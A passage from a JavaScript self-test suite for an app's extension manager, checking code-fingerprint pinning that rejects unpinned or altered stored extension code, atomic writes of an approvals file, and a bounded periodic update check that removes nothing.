    assert.deepEqual(makeApprovalsFile(folder, 'broken.json').load().extensionPins, {})
    assert.ok(!existsSync(pathOf.join(folder, 'extension-approvals.json.new')), 'no half-written file is left beside it')

    // The rules on top of such a store.
    const keptOut = makeApprovalStore({ remote: remoteStore, legacyRead, legacyWrite })
    const asked = []
    const pins = createExtensionPins({ read: (name) => keptOut.read(name), write: (name, value) => keptOut.write(name, value), ready: () => keptOut.ready(), outOfReach: () => keptOut.outOfReach, ask: (q) => asked.push(q), updated: () => 'updated', changed: () => 'changed' })
    const fingerprintA = await codeFingerprint('code a')
    // First start after the move: a copy stored before pins existed gets its pin, once.
    assert.equal(await pins.storedCode('u/old', {}, 'old code'), 'old code', 'before that first pass a stored copy with no pin is still the app\'s own')
    await pins.pinStored({ 'u/old': {} }, async () => 'old code')
    assert.equal(keptOut.read('extensionPins')['u/old'], await codeFingerprint('old code'))
    assert.equal(keptOut.read('extensionPinsState').stored, 'pinned')
    // From then on: a stored copy with no pin is not given one (somebody put it there), and is not run.
    await pins.pinStored({ 'u/new': {} }, async () => 'planted code')
    assert.equal(keptOut.read('extensionPins')['u/new'], undefined)
    assert.equal(await pins.storedCode('u/new', {}, 'planted code'), null)
    // Fetched from its address instead, it is pinned as code just added, and its stored copy is then held to that.
    assert.equal(await pins.checkedCode('u/new', { name: 'New' }, 'code a', null), 'code a')
    assert.equal(keptOut.read('extensionPins')['u/new'], fingerprintA)
    assert.equal(await pins.storedCode('u/new', {}, 'code a'), 'code a')
    assert.equal(await pins.storedCode('u/new', {}, 'code b'), null)
    assert.equal(await pins.storedCode('u/new', { locale: 'extension://C:/mine' }, 'code b'), 'code b', 'the viewer\'s own file is not pinned')
    assert.deepEqual(asked, [])
  } finally {
    if (pathOf.dirname(folder) === pathOf.resolve(tmpdir()) && pathOf.basename(folder).startsWith('shiro-approvals-')) rmSync(folder, { recursive: true, force: true })
  }
})

await ok('periodic extension self-update check is bounded and removes nothing: an extension its address no longer lists is kept', async () => {
  const { readFileSync } = await import('node:fs')
  const text = readFileSync(new URL('../common/modules/extensions/manager.js', import.meta.url), 'utf8')
  assert.ok(/UPDATE_INTERVAL_MS\s*=\s*4\s*\*\s*60\s*\*\s*60\s*\*\s*1_000/.test(text), 'periodic update check is bounded to 4 hours')
  assert.ok(/async checkForUpdates\s*\(/.test(text), 'manual and periodic update checks go through checkForUpdates')
  // Back to one extension, installed and running.
  for (const key of Object.keys(store)) delete store[key]
  x.toasts.length = 0; x.runs.length = 0
  remote.version = '1.0.0'; remote.code = 'export default class { v = 1 }'
  await extensionManager.addSource(SOURCE)
  x.settings.update((value) => ({ ...value, extensionsNew: { shiro: { enabled: false }, [KEY]: { enabled: true, settings: {} } } }))
  await start()
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'])
  // Its address now lists another extension only.
  remote.gone = true
  closed()
  await start()
  assert.ok(sources()[KEY], 'it is still installed')
  assert.deepEqual(ranWith(), ['export default class { v = 1 }'], 'and still runs')
  assert.ok(!x.toasts.some((t) => /Removed/.test(t.title || '')), 'no removal notice')
  remote.gone = false
})

assert.deepEqual(x.errors.filter((e) => !/Failed to load extension|Failed to fetch/.test(e)), [], 'no unexpected error from the manager')
console.log(`extension-pins selftest: ${passed} passed`)
process.exit(0)
